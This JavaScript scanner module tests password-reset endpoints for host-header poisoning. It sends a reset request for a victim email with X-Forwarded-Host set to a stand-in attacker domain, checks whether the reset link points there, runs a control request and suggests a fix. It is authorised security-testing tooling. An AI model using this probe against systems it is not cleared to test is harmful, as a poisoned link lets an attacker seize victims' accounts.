'use strict';

/**
 * Password-reset host-header poisoning.
 *
 * The reset mail is built from the request Host/X-Forwarded-Host. If that value
 * reaches the link, the attacker receives the victim token: account takeover
 * with one unauthenticated request. The probe does not need to receive mail; it
 * reads the generated link from the response, which is what a load balancer or
 * debug page often leaks.
 */
module.exports = {
  id: 'reset-poisoning',
  name: 'Password-reset host poisoning',
  category: 'Browser',
  severity: 'High',
  description: 'Requests a password reset with X-Forwarded-Host set to an attacker domain, then looks for that domain in a reset link in the response. A poisoned link means the token is sent to the attacker host when the victim clicks.',
  tags: ['host-header', 'reset', 'account-takeover', 'intrusive'],
  intrusive: true,
  params: [
    { name: 'path', label: 'Reset endpoint', default: '/forgot', placeholder: '/api/auth/forgot-password' },
    { name: 'email', label: 'Victim email', default: 'victim@lab', help: 'Use an address you own on a real engagement' },
    { name: 'header', label: 'Forwarding header', default: 'X-Forwarded-Host' },
    { name: 'attackHost', label: 'Attacker host', default: 'evil.example' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/forgot');
    const email = String(ctx.params.email || 'victim@lab');
    const header = String(ctx.params.header || 'X-Forwarded-Host');
    const attackHost = String(ctx.params.attackHost || 'evil.example');

    const res = await ctx.http(path, { method: 'POST', headers: { [header]: attackHost }, body: { email } });
    if (!res.ok) { ctx.log(`reset request failed: ${res.error}`); return; }
    const body = String(res.body || '');
    ctx.log(`reset → ${res.status} hostInBody=${body.includes(attackHost)}`);
    if (!body.includes(attackHost)) return;
    if (!/reset|token|password/i.test(body)) return;

    /* Control: the same request WITHOUT the forwarding header must not contain
       the attacker host. A page that prints every request header for debugging
       reflects the value whether or not the reset link was built from it, and
       that reflection is the classic false positive for this class. Only the
       host-poisoned request carrying it makes the link claim real. */
    const clean = await ctx.http(path, { method: 'POST', body: { email } });
    const cleanBody = String(clean.body || '');
    const cleanHasHost = cleanBody.includes(attackHost);
    ctx.log(`control (no ${header}) → ${clean.status || clean.error} hostInBody=${cleanHasHost}`);
    if (typeof ctx.control === 'function') ctx.control('control:same-request-without-the-forwarding-header');

    const linkMatch = new RegExp(`https?://${attackHost.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}[^\\s"'<>]*`, 'i').exec(body);
    if (cleanHasHost) {
      ctx.log('the host appears without the header we sent; this is reflection, not a poisoned link');
      return;
    }
    /* A debug page can also echo the header value in a raw request dump. The
       claim needs a URL POSITION, not just the string somewhere in the body. */
    if (!linkMatch) {
      ctx.log('the host is in the body but not inside a URL; that is a header dump, not a reset link');
      return;
    }
    ctx.finding({
      severity: 'High',
      title: `Password-reset token link built from ${header}`,
      endpoint: res.url,
      param: header,
      payload: attackHost,
      confidence: 'confirmed',
      evidence: {
        status: res.status,
        header,
        attackHost,
        link: linkMatch ? linkMatch[0].slice(0, 300) : null,
        cleanRequestStatus: clean.status || clean.error,
        sample: body.slice(0, 500),
        control: { withoutHeader: clean.status || clean.error, meaning: 'the same request without the forwarding header contained no attacker-host URL' },
      },
      note: 'The token link was built from a client-controlled header on the poisoned request only. Send the link to an address you own to confirm the token is usable before submitting; do not click a victim link.',
      remediation: 'Build absolute links from a configured canonical origin, never from Host or forwarding headers; reject requests whose Host is not in the allow-list before generating mail.',
    });
  },
};